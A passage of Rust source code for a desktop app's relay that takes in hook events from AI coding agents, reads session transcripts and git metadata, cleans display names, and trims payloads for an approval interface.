/// out. The same reader as `top_level_strings` in src-tauri/src/pipe.rs.
fn top_level_strings(data: &[u8], wanted: &[&str]) -> std::collections::HashMap<String, String> {
    let mut found = std::collections::HashMap::new();
    let (mut depth, mut i) = (0usize, 0usize);
    let mut key: Option<String> = None;
    let mut value_next = false;
    while i < data.len() {
        match data[i] {
            b'"' => {
                let start = i;
                i += 1;
                while i < data.len() && data[i] != b'"' {
                    i += if data[i] == b'\\' { 2 } else { 1 };
                }
                let Some(token) = data.get(start..=i) else { break };
                if depth == 1 {
                    let text = serde_json::from_slice::<String>(token).ok();
                    if value_next {
                        if let (Some(k), Some(v)) = (key.take(), text) {
                            if wanted.contains(&k.as_str()) {
                                found.insert(k, v);
                            }
                        }
                        value_next = false;
                    } else {
                        key = text;
                    }
                }
            }
            b':' if depth == 1 => value_next = true,
            b',' if depth == 1 => {
                key = None;
                value_next = false;
            }
            b'{' | b'[' => {
                depth += 1;
                if depth > 1 {
                    value_next = false;
                }
            }
            b'}' | b']' => depth = depth.saturating_sub(1),
            _ => {}
        }
        i += 1;
    }
    found
}

/// How much of a transcript the relay reads: its start, for the folder the
/// session began in, and its end, for its title — Claude Code writes the title
/// again every 40–80 KB, so the newest one is always in the last 256 KB.
const TRANSCRIPT_HEAD: u64 = 16 * 1024;
const TRANSCRIPT_TAIL: u64 = 256 * 1024;
/// How long the relay waits for a transcript before going on without it.
const TRANSCRIPT_WAIT: Duration = Duration::from_millis(200);
/// Longest session title and start folder passed on, in characters.
const MAX_TITLE: usize = 120;
const MAX_ROOT: usize = 4_096;

/// Claude Code's events that may name a session: those that open it, ask
/// something or end a turn. After a `/rename` the next one carries the new title.
const NAMING_EVENTS: &[&str] = &["SessionStart", "UserPromptSubmit", "PermissionRequest", "Notification", "Stop"];

/// The two ends of a session's transcript.
struct Transcript {
    head: Vec<u8>,
    tail: Vec<u8>,
    /// The tail starts inside the file: its first line is a fragment.
    tail_cut: bool,
}

/// Reads the ends of the transcript Claude Code names, on a thread of its own:
/// past `TRANSCRIPT_WAIT` (a slow disk, a path that is no plain file) the event
/// goes without it, so it never holds Claude Code up.
fn read_transcript(path: &str) -> Option<Transcript> {
    let path = PathBuf::from(path);
    in_time(move || transcript_ends(&path))
}

/// What `look` finds on the disk, on a thread of its own and within
/// `TRANSCRIPT_WAIT`: a disk that is slower than that holds nobody up.
fn in_time<T: Send + 'static>(look: impl FnOnce() -> Option<T> + Send + 'static) -> Option<T> {
    let (tx, rx) = mpsc::channel();
    std::thread::spawn(move || {
        let _ = tx.send(look());
    });
    rx.recv_timeout(TRANSCRIPT_WAIT).ok().flatten()
}

/// Where Claude Code says how its session is doing (`pulse.rs` in the app):
/// `sessions/<pid>.json` in its folder, for the nearest of the processes above the
/// relay that has one. Its folder is the one it was given (`CLAUDE_CONFIG_DIR`), or
/// the one its transcript is in (`<folder>/projects/<project>/<session>.jsonl`).
fn pulse_file(config: Option<&Path>, transcript: &str, chain: &[(u32, String)]) -> Option<PathBuf> {
    let mut folders: Vec<PathBuf> = config.map(Path::to_path_buf).into_iter().collect();
    let above: Vec<&Path> = Path::new(transcript).ancestors().collect();
    if let [_, _, projects, folder, ..] = above[..] {
        if projects.file_name().is_some_and(|name| name == "projects") {
            folders.push(folder.to_path_buf());
        }
    }
    folders.retain(|folder| folder.is_absolute());
    folders.dedup();
    let pids: Vec<u32> = chain.iter().map(|(pid, _)| *pid).collect();
    in_time(move || {
        pids.iter()
            .flat_map(|pid| folders.iter().map(move |folder| folder.join("sessions").join(format!("{pid}.json"))))
            .find(|file| std::fs::symlink_metadata(file).is_ok_and(|meta| meta.is_file()))
    })
}

/// Only an absolute path to a `.jsonl` plain file is read, never through a link.
fn transcript_ends(path: &Path) -> Option<Transcript> {
    if !path.is_absolute() || path.extension().and_then(|e| e.to_str()) != Some("jsonl") {
        return None;
    }
    if !std::fs::symlink_metadata(path).ok()?.is_file() {
        return None;
    }
    let mut file = os::open_plain_file(path)?;
    let len = file.metadata().ok().filter(std::fs::Metadata::is_file)?.len();
    let mut head = Vec::new();
    (&mut file).take(TRANSCRIPT_HEAD).read_to_end(&mut head).ok()?;
    let start = len.saturating_sub(TRANSCRIPT_TAIL);
    file.seek(SeekFrom::Start(start)).ok()?;
    let mut tail = Vec::new();
    file.take(TRANSCRIPT_TAIL).read_to_end(&mut tail).ok()?;
    Some(Transcript { head, tail, tail_cut: start > 0 })
}

/// What a transcript says about its session: its title — the newest `/rename`
/// (`custom-title`), else the newest one Claude Code gave it (`ai-title`) — and
/// the folder it started in (the first record's `cwd`). A record counts by its
/// own type only: a message that quotes one is not a title.
fn session_names(transcript: &Transcript) -> (Option<String>, Option<String>) {
    let root = transcript.head.split(|b| *b == b'\n').find_map(|line| {
        let record = serde_json::from_slice::<serde_json::Value>(line).ok()?;
        Some(clean_name(record.get("cwd")?.as_str()?, MAX_ROOT)).filter(|cwd| !cwd.is_empty())
    });
    let lines = transcript.tail.split(|b| *b == b'\n').skip(usize::from(transcript.tail_cut));
    let lines: Vec<&[u8]> = lines.collect();
    let mut made = None;
    for line in lines.into_iter().rev() {
        let mentions = |marker: &[u8]| line.windows(marker.len()).any(|w| w == marker);
        if !mentions(b"custom-title") && !mentions(b"ai-title") {
            continue;
        }
        let Ok(record) = serde_json::from_slice::<serde_json::Value>(line) else { continue };
        let text = |key: &str| {
            let title = clean_name(record.get(key)?.as_str()?, MAX_TITLE);
            (!title.is_empty()).then_some(title)
        };
        match record.get("type").and_then(|v| v.as_str()) {
            Some("custom-title") => {
                if let Some(title) = text("customTitle") {
                    return (Some(title), root);
                }
            }
            Some("ai-title") if made.is_none() => made = text("aiTitle"),
            _ => {}
        }
    }
    (made, root)
}

/// The id of the session's first message. A branch of a session (`/branch`,
/// `--fork-session`) is a session of its own that begins with the same one, which is all
/// that tells whose branch it is (`trap.rs` in the app).
fn first_message(transcript: &Transcript) -> Option<String> {
    transcript.head.split(|b| *b == b'\n').find_map(|line| {
        let record = serde_json::from_slice::<serde_json::Value>(line).ok()?;
        if !matches!(record.get("type")?.as_str()?, "user" | "assistant") {
            return None;
        }
        let id = record.get("uuid")?.as_str()?;
        let plain = (8..=64).contains(&id.len()) && id.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-');
        plain.then(|| id.to_string())
    })
}

/// How much of its context a Codex session has used, and of the plan it runs on: Codex
/// writes that into its transcript after every answer (`token_count`). The same fields as
/// Claude Code's status line gives (`status_payload`).
fn codex_usage(transcript: &Transcript) -> Option<serde_json::Value> {
    let marker = b"\"token_count\"";
    let lines = transcript.tail.split(|b| *b == b'\n').skip(usize::from(transcript.tail_cut));
    let lines: Vec<&[u8]> = lines.filter(|line| line.windows(marker.len()).any(|w| w == marker)).collect();
    let said = lines.into_iter().rev().find_map(|line| {
        let mut record = serde_json::from_slice::<serde_json::Value>(line).ok()?;
        let said = record.get_mut("payload")?.take();
        (said["type"] == "token_count").then_some(said)
    })?;
    let window = said["info"]["model_context_window"].as_f64().filter(|size| *size > 0.0);
    let held = said["info"]["last_token_usage"]["total_tokens"].as_f64();
    let mut usage = serde_json::json!({
        "context_used": window.zip(held).map(|(size, held)| (held / size * 100.0).min(100.0)),
    });
    let limits = &said["rate_limits"];
    // Some models have a limit of their own beside the plan's.
    if matches!(limits["limit_id"].as_str(), None | Some("codex")) {
        for name in ["primary", "secondary"] {
            let Some(minutes) = limits[name]["window_minutes"].as_f64() else { continue };
            let key = if minutes <= 24.0 * 60.0 { "five_hour" } else { "seven_day" };
            usage[key] =
                serde_json::json!({ "used": limits[name]["used_percent"], "resets_at": limits[name]["resets_at"] });
        }
    }
    Some(usage)
}

/// A claude.ai plan has stopped the session (`StopFailure`): when its limit resets, whether Claude Code goes on by itself
/// then, and whether that is its own word. It writes the limit into its transcript as an error of its own, and as it sets
/// itself to wait, or won't any more, a notice right after or before that. Where it goes on and runs into the limit again
/// without a word, the prompt it went on with is its own; after three of those it gives up. None when nothing there says
/// so: a transcript Claude Code writes in another way one day is no reason to claim anything.
fn plan_limit(transcript: &Transcript) -> Option<(serde_json::Value, bool)> {
    const LIMIT: &str = "usage_limit_reached";
    const TRIES: usize = 3;
    let lines = transcript.tail.split(|b| *b == b'\n').skip(usize::from(transcript.tail_cut));
    let marks: [&[u8]; 3] = [LIMIT.as_bytes(), b"\"informational\"", b"\"origin\""];
    let speaks = |line: &&[u8]| marks.iter().any(|mark| line.windows(mark.len()).any(|w| w == *mark));
    let lines: Vec<&[u8]> = lines.filter(speaks).collect();
    let mut records = lines.into_iter().rev().filter_map(|line| serde_json::from_slice::<serde_json::Value>(line).ok());
    // What a notice says of it: that it waits, or that it no longer does. That a limit has reset is about the one before.
    let notice = |record: &serde_json::Value| {
        let says = record["content"].as_str().filter(|_| record["subtype"] == "informational")?.to_ascii_lowercase();
        let waits = ["continue automatically", "continuing automatically"].iter().any(|words| says.contains(words));
        (says.contains("automatic") && !says.starts_with("usage limit reset ")).then_some(waits)
    };
    let prompt = |record: &serde_json::Value| {
        record["origin"]["kind"].as_str().filter(|_| record["type"] == "user").map(|whose| whose == "auto-continuation")
    };
    let (mut waits, mut old) = (None, false);
    let limit = records.by_ref().find(|record| {
        // The newest notice counts: one that was set to wait may have been told not to.
        waits = waits.or_else(|| notice(record));
        old |= prompt(record).is_some();
        record["apiError"] == LIMIT && record["isSidechain"] != true
    });
    // What came after a prompt isn't written down yet, where the last limit stands before that.
    let limit = limit.filter(|_| !old)?;
    let mut tries = 0;
    for record in records {
        if tries == 0 {
            waits = waits.or_else(|| notice(&record));
        }
        match prompt(&record) {
            Some(true) => tries += 1,
            Some(false) => break,
            None => {}
        }
    }
    let resets = &limit["apiErrorParams"]["rate_limit_info"]["resetsAt"];
    let goes_on = waits.unwrap_or((1..TRIES).contains(&tries));
    Some((serde_json::json!({ "resets_at": resets.as_f64(), "goes_on": goes_on }), waits.is_some()))
}

/// The hook runs while Claude Code still writes: the notice, and at times the limit itself, come some 30 ms after it has
/// begun. It is waited for as long as that can take on a busy computer; nobody waits for this hook.
fn plan_limit_of(read: impl Fn() -> Option<Transcript>) -> Option<serde_json::Value> {
    const WITHIN: Duration = Duration::from_millis(600);
    let begun = Instant::now();
    loop {
        let limit = plan_limit(&read()?);
        match limit {
            Some((limit, true)) => return Some(limit),
            _ if begun.elapsed() >= WITHIN => return limit.map(|(limit, _)| limit),
            _ => std::thread::sleep(Duration::from_millis(30)),
        }
    }
}

/// What Claude Code calls a command it lets go on in the back, and a watch it keeps: the name to end it by.
fn background_task(map: &serde_json::Map<String, serde_json::Value>) -> Option<String> {
    let result = map.get("tool_response")?;
    let id = ["backgroundTaskId", "taskId"].iter().find_map(|key| result.get(key)?.as_str())?;
    let plain = (1..=64).contains(&id.len()) && id.bytes().all(|b| b.is_ascii_alphanumeric() || b"-_".contains(&b));
    plain.then(|| id.to_string())
}

/// The longest answer passed on, in bytes: a long one is read in the terminal.
const MAX_ANSWER: usize = 16 * 1024;

/// The agent's last words of a turn, taken out of its `Stop` event, and whether
/// they had to be cut: Claude Code, Codex and Qwen Code call them
/// `last_assistant_message`, Gemini CLI `prompt_response`, Cursor `text`.
fn last_answer(map: &mut serde_json::Map<String, serde_json::Value>) -> Option<(String, bool)> {
    let mut found = None;
    for field in ["last_assistant_message", "prompt_response", "text"] {
        let value = map.remove(field);
        found = found.or_else(|| value.and_then(|v| v.as_str().map(str::trim).map(String::from)));
    }
    let mut text = found.filter(|text| !text.is_empty())?;
    let cut = text.len() > MAX_ANSWER;
    if cut {
        let mut end = MAX_ANSWER;
        while !text.is_char_boundary(end) {
            end -= 1;
        }
        text.truncate(end);
    }
    Some((text, cut))
}

/// Folders looked at for a `.git`, the session's own first.
const MOST_FOLDERS: usize = 24;
/// Longest branch name passed on, in characters.
const MAX_BRANCH: usize = 80;

/// What git says of the folder a session works in.
#[derive(Debug, Default, PartialEq)]
struct Checkout {
    /// Its branch, or the start of the commit it is at where it is on none.
    branch: Option<String>,
    /// Where it is a work tree beside the main one: the project's name, and its own.
    tree: Option<(String, String)>,
}

/// Reads it from the repository's own files: no git is run, whose settings may
/// start a program of the repository's choice. On a thread of its own, like the
/// transcript, and for as long at most.
fn read_checkout(cwd: &str) -> Checkout {
    let cwd = PathBuf::from(cwd);
    in_time(move || checkout_of(&cwd)).unwrap_or_default()
}

/// The repository `cwd` is in. A worktree's and a submodule's `.git` is a file
/// that says where the real folder is.
fn checkout_of(cwd: &Path) -> Option<Checkout> {
    if !cwd.is_absolute() {
        return None;
    }
    let small = |path: &Path| {
        let meta = std::fs::metadata(path).ok().filter(|m| m.is_file() && m.len() <= 4096)?;
        let mut text = String::new();
        os::open_plain_file(path)?.take(meta.len()).read_to_string(&mut text).ok()?;
        Some(text)
    };
    let (folder, git) = cwd
        .ancestors()
        .take(MOST_FOLDERS)
        .map(|folder| (folder, folder.join(".git")))
        .find(|(_, git)| std::fs::symlink_metadata(git).is_ok())?;
    let (git, tree) = match small(&git) {
        Some(says) => {
            let git = folder.join(says.trim().strip_prefix("gitdir:")?.trim());
            let tree = names_of(folder, &git);
            (git, tree)
        }
        None => (git, None),
    };
    let head = small(&git.join("HEAD"))?;
    let head = head.trim();
    let name = match head.strip_prefix("ref:") {
        Some(branch) => {
            let branch = branch.trim();
            let branch = branch.strip_prefix("refs/heads/").unwrap_or(branch);
            // What a repository with git's newer ref storage leaves here.
            clean_name(if branch == ".invalid" { "" } else { branch }, MAX_BRANCH)
        }
        None if head.len() >= 40 && head.bytes().all(|b| b.is_ascii_hexdigit()) => head[..7].to_string(),
        None => return None,
    };
    Some(Checkout { branch: Some(name).filter(|name| !name.is_empty()), tree })
}

/// The project's name and its own, of a work tree in `folder` that git keeps in
/// `<project>/.git/worktrees/<id>`. None for a submodule, which is a project itself.
fn names_of(folder: &Path, git: &Path) -> Option<(String, String)> {
    let name = |path: &Path| path.file_name().map(|name| name.to_string_lossy().into_owned());
    let all = git.parent().filter(|all| name(all).as_deref() == Some("worktrees"))?;
    let common = all.parent()?;
    // A bare repository is called `shop.git`, or lies in the project as `.bare`.
    let project = match name(common)? {
        hidden if hidden.starts_with('.') => name(common.parent()?)?,
        bare => bare.trim_end_matches(".git").to_string(),
    };
    // Some tools give each a folder with a name of its own, and in that the project's.
    let own = name(folder).filter(|own| *own != project).or_else(|| name(folder.parent()?))?;
    let (project, own) = (clean_name(&project, MAX_BRANCH), clean_name(&own, MAX_BRANCH));
    (!project.is_empty() && !own.is_empty()).then_some((project, own))
}

/// Text a person or a model chose, made fit to show as a name: controls and
/// characters that draw nothing or turn the text around are dropped, any run of
/// spaces becomes one, and it is cut to `max` characters.
fn clean_name(text: &str, max: usize) -> String {
    let mut out = String::new();
    let (mut count, mut space) = (0, false);
    for c in text.chars() {
        if c.is_whitespace() {
            space = count > 0;
            continue;
        }
        if c.is_control() || draws_nothing(c) {
            continue;
        }
        if count + usize::from(space) + 1 > max {
            break;
        }
        if space {
            out.push(' ');
            count += 1;
            space = false;
        }
        out.push(c);
        count += 1;
    }
    out
}

/// Characters that draw nothing or turn the text around: bidi controls,
/// zero-width spaces and joiners, the soft hyphen, blank-looking letters,
/// variation selectors, tag characters and the unassigned characters Unicode
/// reserves as invisible.
fn draws_nothing(c: char) -> bool {
    matches!(
        c,
        '\u{00AD}'
            | '\u{034F}'
            | '\u{061C}'
            | '\u{115F}'
            | '\u{1160}'
            | '\u{17B4}'
            | '\u{17B5}'
            | '\u{180B}'..='\u{180F}'
            | '\u{200B}'..='\u{200F}'
            | '\u{202A}'..='\u{202E}'
            | '\u{2060}'..='\u{206F}'
            | '\u{2800}'
            | '\u{3164}'
            | '\u{FE00}'..='\u{FE0F}'
            | '\u{FEFF}'
            | '\u{FFA0}'
            | '\u{FFF0}'..='\u{FFFB}'
            | '\u{13430}'..='\u{1343F}'
            | '\u{E0000}'..='\u{E0FFF}'
    )
}

/// Turns the raw hook JSON into the line sent over the pipe. Split from
/// `read_event` so it can be tested without stdin or a real environment: what
/// the environment says comes in as `context`.
fn prepare(
    raw: &[u8],
    provider: &str,
    arg_event: String,
    parents: Option<Vec<(u32, String)>>,
    context: &Context,
) -> Option<Ready> {
    // Some shells hand us a UTF-8 BOM; serde_json would choke on it.
    let raw = raw.strip_prefix(&[0xEF, 0xBB, 0xBF]).unwrap_or(raw);

    let mut payload = serde_json::from_slice::<serde_json::Value>(raw).ok()?;
    let map = payload.as_object_mut()?;
    // `nobi_*` fields are the relay's own: none may come in with the event.
    map.retain(|key, _| !key.starts_with("nobi_"));

    // The event name is passed as argv[1] by the hook command; the JSON usually
    // carries it too. Trust argv when the JSON is missing it.
    let source_event = map
        .get("hook_event_name")
        .and_then(|v| v.as_str())
        .map(str::to_string)
        .filter(|s| !s.is_empty())
        .unwrap_or(arg_event);
    let mut event = event_name(provider, &source_event).to_string();

    if let Some(agent) = agent_name(provider) {
        map.insert("agent_name".into(), serde_json::Value::String(agent.into()));
    }
    // Shown, never answered: the app records its requests and gives them no card.
    let shown_only = shown_only(provider);
    if let Some(name) = shown_only {
        map.insert("nobi_agent".into(), serde_json::Value::String(name.into()));
    }
    let row = table::row(provider);
    // Nobi's plugins say whether they take the app's words: one from before they did
    // doesn't, and would lose them.
    let plugin = row.deny == Deny::Plugin;
    let hears = map.remove("hears").and_then(|v| v.as_bool()).unwrap_or(false) || !plugin;
    // …and whether the agent can be made to ask about a call (OpenCode 2 can, 1 can't).
    if map.remove("asks").and_then(|v| v.as_bool()) == Some(true) && plugin {
        map.insert("nobi_can_ask".into(), serde_json::Value::Bool(true));
    }
    // An event the island has no name for is not relayed at all. Nobi's own question
    // whether the way is open has no name with an agent, either.
    if source_event != PING {
        event = (row.read)(row, map, &source_event)?;
        map.insert("hook_event_name".into(), serde_json::Value::String(event.clone()));
    }

    // Whether the agent would ask about the call at all, where only its own files say.
    if let (true, "PreToolUse", Some(look)) = (context.looks, event.as_str(), row.mode) {
        if let Some(mode) = look(map) {
            let known = row.spells.modes.iter().find(|(own, _)| *own == mode);
            let mode = known.map_or(mode.as_str(), |(_, ours)| ours);
            map.insert("permission_mode".into(), serde_json::Value::String(mode.into()));
        }
    }

    if !plugin {
        map.remove(agents::CHANGES);
    }
    let changes = if event == "PostToolUse" { file_changes(map) } else { Vec::new() };
    map.remove(agents::CHANGES);
    if let Some(task) = (provider == "claude" && event == "PostToolUse").then(|| background_task(map)).flatten() {
        map.insert("nobi_task".into(), serde_json::Value::String(task));
    }

    result::read(map, &event, provider);

    // Claude Code's session title and the folder it started in, from its
    // transcript, which itself is never passed on (`DROPPED_FIELDS`).
    if provider == "claude" && NAMING_EVENTS.contains(&event.as_str()) {
        let path = map.get("transcript_path").and_then(|v| v.as_str()).filter(|p| !p.is_empty());
        if let Some(transcript) = context.transcript.zip(path).and_then(|(read, path)| read(path)) {
            let (title, root) = session_names(&transcript);
            if let Some(title) = title {
                map.insert("nobi_title".into(), serde_json::Value::String(title));
            }
            if let Some(root) = root {
                map.insert("nobi_root".into(), serde_json::Value::String(root));
            }
            if let Some(first) = first_message(&transcript) {
                map.insert("nobi_first".into(), serde_json::Value::String(first));
            }
        }
    }

    if provider == "claude" && event == "StopFailure" && map.get("error").is_some_and(|error| error == "rate_limit") {
        let path = map.get("transcript_path").and_then(|v| v.as_str()).filter(|p| !p.is_empty());
        let limit = context.transcript.zip(path).and_then(|(read, path)| plan_limit_of(|| read(path)));
        if let Some(limit) = limit {
            map.insert("nobi_limit".into(), limit);
        }
    }

    if provider == "codex" && matches!(event.as_str(), "Stop" | "PostToolUse" | "SessionStart") {
        let path = map.get("transcript_path").and_then(|v| v.as_str()).filter(|p| !p.is_empty());
        let transcript = context.transcript.zip(path).and_then(|(read, path)| read(path));
        if let Some(usage) = transcript.and_then(|transcript| codex_usage(&transcript)) {
            map.insert("nobi_usage".into(), usage);
        }
    }

    if let (Some(chain), "claude") = (&parents, provider) {
        let transcript = map.get("transcript_path").and_then(|v| v.as_str()).unwrap_or_default();
        if let Some(file) = pulse_file(context.config.as_deref(), transcript, chain) {
            map.insert("nobi_pulse".into(), serde_json::Value::String(file.to_string_lossy().into_owned()));
        }
    }

    // What the agent said last, for the island to show at the end of a turn.
    let answer = (event == "Stop").then(|| last_answer(map)).flatten();

    for field in DROPPED_FIELDS {
        map.remove(*field);
    }

    let cwd_missing = map.get("cwd").and_then(|v| v.as_str()).map(str::is_empty).unwrap_or(true);
    if cwd_missing {
        if let Some(cwd) = &context.cwd {
            map.insert("cwd".into(), serde_json::Value::String(cwd.clone()));
        }
    }

    // A tool that names no session gets one per folder, under its own name.
    if let Some(tag) = provider.strip_prefix(AGENT_PREFIX) {
        let named = map.get("session_id").and_then(|v| v.as_str()).is_some_and(|id| !id.is_empty());
        if !named {
            let cwd = map.get("cwd").and_then(|v| v.as_str()).unwrap_or_default().to_string();
            map.insert("session_id".into(), serde_json::Value::String(format!("{tag}:{cwd}")));
        }
    }

    // Which terminal the session runs in — context only, never a filter.
    // `entrypoint` says which Claude Code it is: the CLI, the VS Code extension
    // or the Code tab of the Claude desktop app ("claude-desktop").
    for (key, value) in [
        ("term_program", &context.term_program),
        ("wt_session", &context.wt_session),
        ("vscode_pid", &context.vscode_pid),
        ("entrypoint", &context.entrypoint),
    ] {
        if !map.contains_key(key) {
            map.insert(key.into(), serde_json::Value::String(value.clone()));
        }
    }

    if let Some(chain) = parents {
        let list: Vec<serde_json::Value> =
            chain.into_iter().map(|(pid, name)| serde_json::json!({ "pid": pid, "name": name })).collect();
        map.insert("nobi_parents".into(), serde_json::Value::Array(list));
        if !context.place.is_empty() {
            let place: serde_json::Map<String, serde_json::Value> =
                context.place.iter().map(|(name, value)| ((*name).to_string(), value.clone().into())).collect();
            map.insert("nobi_place".into(), serde_json::Value::Object(place));
        }
    }

    if NAMING_EVENTS.contains(&event.as_str()) {
        let cwd = map.get("cwd").and_then(|v| v.as_str()).filter(|cwd| !cwd.is_empty());
        let checkout = context.git.zip(cwd).map(|(read, cwd)| read(cwd)).unwrap_or_default();
        if let Some(branch) = checkout.branch {
            map.insert("nobi_branch".into(), serde_json::Value::String(branch));
        }
        if let Some((of, name)) = checkout.tree {
            map.insert("nobi_tree".into(), serde_json::json!({ "of": of, "name": name }));
        }
    }

    let text = |key: &str| map.get(key).and_then(|v| v.as_str()).unwrap_or_default().to_string();
    let gated = provider == "claude"
        && event == "PreToolUse"
        && (interactive_tool(&text("tool_name"))
            || desktop_gate(&text("entrypoint"), &text("tool_name"), &text("permission_mode")));
    if gated {
        event = "PermissionRequest".to_string();
        map.insert("hook_event_name".into(), serde_json::Value::String(event.clone()));
        map.insert("nobi_via".into(), serde_json::Value::String("PreToolUse".into()));
    }

    // The brake has to see all of what would run, as an approval does.
    let checked = hears && words::wanted(provider, &event, gated);
    if checked {
        map.insert(CHECK_FLAG.into(), serde_json::Value::Bool(true));
    }

    let whole = event == "PermissionRequest" || (checked && event == "PreToolUse");
    let limit = if whole { MAX_APPROVAL_FIELD_LEN } else { MAX_FIELD_LEN };
    if truncate_strings(&mut payload, limit) {
        flag_cut(&mut payload);
    }

    // Added after the cut: the diff and the answer have their own, larger caps.
    if let (false, Some(map)) = (changes.is_empty(), payload.as_object_mut()) {
        map.insert("nobi_changes".into(), changes.into());
    }
    if let (Some((text, cut)), Some(map)) = (answer, payload.as_object_mut()) {
        map.insert("nobi_answer".into(), serde_json::json!({ "text": text, "cut": cut }));
    }

    // One line, ended by a newline: the app reads up to it and drops a frame
    // that ends without one.
    let mut line = fit_frame(&mut payload, limit);
    line.push('\n');
    Some(Ready { line, event, gated, checked })
}

fn flag_cut(payload: &mut serde_json::Value) {
    if let Some(map) = payload.as_object_mut() {
        map.insert(TRUNCATED_FLAG.into(), serde_json::Value::Bool(true));
    }
}

/// The payload as the JSON line the app reads (no newline), cut to fit
/// `MAX_FRAME`.
///
/// Usually it fits as it is. When it does not — a MultiEdit of many large edits,
/// an MCP call with many large arguments — every string longer than some length
/// is cut to that length, the longest at which the line fits, so each field
/// keeps as much as the others. Top-level strings keep at least
/// `KEEP_TOP_LEVEL`. The payload is then flagged as cut, which the app scores as
/// high risk and never lets a rule or grant approve: what the card shows is not
/// all of what would run.
///
/// If even `MIN_FIELD_LEN` is not enough, the request's shape itself is too large
/// to show (say, an argument holding a hundred thousand numbers). The line then
/// goes as it is: the app refuses it, writes what its start says into the
/// history, and the host asks in its own way, where the whole request is seen.
fn fit_frame(payload: &mut serde_json::Value, limit: usize) -> String {
    let line = to_json(payload);
    if line.len() <= MAX_FRAME {
        return line;
    }
    // The longest cap that fits; caps are tried on copies, so a cap that does
    // not fit leaves nothing behind. Cutting shorter can only shrink the line
    // (give or take the three bytes of a "…"), so halving the range works.
    let (mut lo, mut hi) = (MIN_FIELD_LEN.min(limit), limit);
    let mut best: Option<(serde_json::Value, String)> = None;
    while lo < hi {
        let cap = lo + (hi - lo) / 2;
        let mut trial = payload.clone();
        if cap_strings(&mut trial, cap) {
            flag_cut(&mut trial);
        }
        let candidate = to_json(&trial);
        if candidate.len() <= MAX_FRAME {
            best = Some((trial, candidate));
            lo = cap + 1;
        } else {
            hi = cap;
        }
    }
    match best {
        Some((trial, candidate)) => {
            *payload = trial;
            candidate
        }
        None => line,
    }
}

/// `truncate_strings` for a whole payload, sparing the top-level strings down to
/// `KEEP_TOP_LEVEL`. True when anything was cut.
fn cap_strings(payload: &mut serde_json::Value, cap: usize) -> bool {
    match payload.as_object_mut() {
        Some(map) => map.values_mut().fold(false, |cut, value| {
            let limit = if value.is_string() { cap.max(KEEP_TOP_LEVEL) } else { cap };
            truncate_strings(value, limit) | cut
        }),
        None => truncate_strings(payload, cap),
    }
}

/// Compact JSON with `LEAD_KEYS` first, whatever order the map keeps its keys in.
fn to_json(payload: &serde_json::Value) -> String {
    let Some(map) = payload.as_object() else { return payload.to_string() };
    let lead = LEAD_KEYS.iter().filter_map(|key| map.get(*key).map(|value| (*key, value)));
    let rest = map.iter().filter(|(key, _)| !LEAD_KEYS.contains(&key.as_str())).map(|(k, v)| (k.as_str(), v));
    let mut out = String::from("{");
    for (i, (key, value)) in lead.chain(rest).enumerate() {
        if i > 0 {
            out.push(',');
        }
        out.push_str(&serde_json::Value::from(key).to_string());
        out.push(':');
        out.push_str(&value.to_string());
    }
    out.push('}');
    out
}

/// Longest diff forwarded with a file change, in bytes.
const MAX_DIFF_LEN: usize = 12_000;

/// Files of one patch that are told of.
const MAX_PATCHED: usize = 100;

/// What a finished file edit changed, for the island's change list: the file,
/// lines added and removed, and a short diff. A patch of Codex's changes several, and a
/// plugin of ours may have it all at hand (`agents::CHANGES`).
/// Display only: nothing here is ever approved.
fn file_changes(map: &serde_json::Map<String, serde_json::Value>) -> Vec<serde_json::Value> {
    let text = |key: &str| map.get(key).and_then(|v| v.as_str());
    // The frame has room for so much in all.
    let mut room = MAX_DIFF_LEN * 2;
    let mut change = |file: &str, (created, gone): (bool, bool), lines: &[String]| {
        let mut change = changed(file, created, lines, room.min(MAX_DIFF_LEN));
        if gone {
            change["gone"] = true.into();
        }
        room -= change["diff"].as_str().map_or(0, str::len).min(room);
        change
    };
    if let Some(known) = map.get(agents::CHANGES).and_then(|known| known.as_array()) {
        let told = known.iter().filter_map(|one| {
            let lines: Vec<String> = one["diff"].as_str()?.lines().map(str::to_string).collect();
            Some(change(one["file"].as_str()?, (one["created"] == true, one["gone"] == true), &lines))
        });
        return told.take(MAX_PATCHED).collect();
    }
    if text("tool_name") != Some("apply_patch") {
        return file_change(map).into_iter().collect();
    }
    let patch = map.get("tool_input").and_then(|input| input.get("command")).and_then(|v| v.as_str());
    let parts = patch.map(patch::parts).unwrap_or_default();
    let told = parts.iter().map(|part| {
        let lines: Vec<String> = part.lines.iter().map(ToString::to_string).collect();
        change(part.file, (part.created, part.gone), &lines)
    });
    told.take(MAX_PATCHED).collect()
}

/// The change of an agent that edits one file at a time. Taken from Claude Code's own patch
/// (`tool_response.structuredPatch`) when it sends one, else from the edit's input.
fn file_change(map: &serde_json::Map<String, serde_json::Value>) -> Option<serde_json::Value> {
    let tool = map.get("tool_name")?.as_str()?;
    if !matches!(tool, "Edit" | "MultiEdit" | "Write" | "NotebookEdit") {
        return None;
    }
    let input = map.get("tool_input")?;
    let file = input.get("file_path").or_else(|| input.get("notebook_path"))?.as_str()?.to_string();
    let response = map.get("tool_response");
    let created = response.and_then(|r| r.get("type")).and_then(|v| v.as_str()) == Some("create");

    let mut lines: Vec<String> = Vec::new();
    let patch = response.and_then(|r| r.get("structuredPatch")).and_then(|v| v.as_array()).filter(|p| !p.is_empty());
    if let Some(hunks) = patch {
        for hunk in hunks {
            let n = |k: &str| hunk.get(k).and_then(|v| v.as_u64()).unwrap_or(0);
            lines.push(format!("@@ -{},{} +{},{} @@", n("oldStart"), n("oldLines"), n("newStart"), n("newLines")));
            for l in hunk.get("lines").and_then(|v| v.as_array()).into_iter().flatten() {
                if let Some(text) = l.as_str() {
                    lines.push(text.to_string());
                }
            }
        }
    } else {
        let text = |v: Option<&serde_json::Value>| v.and_then(|v| v.as_str()).unwrap_or("").to_string();
        let mut pair = |old: String, new: String| {
            lines.extend(old.lines().map(|l| format!("-{l}")));
            lines.extend(new.lines().map(|l| format!("+{l}")));
        };
        match tool {
            "Edit" => pair(text(input.get("old_string")), text(input.get("new_string"))),
            "MultiEdit" => {
                for edit in input.get("edits").and_then(|v| v.as_array()).into_iter().flatten() {
                    pair(text(edit.get("old_string")), text(edit.get("new_string")));
                }
            }
            "Write" => pair(String::new(), text(input.get("content"))),
            _ => pair(String::new(), text(input.get("new_source"))),
        }
    }

    Some(changed(&file, created, &lines, MAX_DIFF_LEN))
}

/// A change as the island hears of it, with so much of its diff at the most.
fn changed(file: &str, created: bool, lines: &[String], room: usize) -> serde_json::Value {
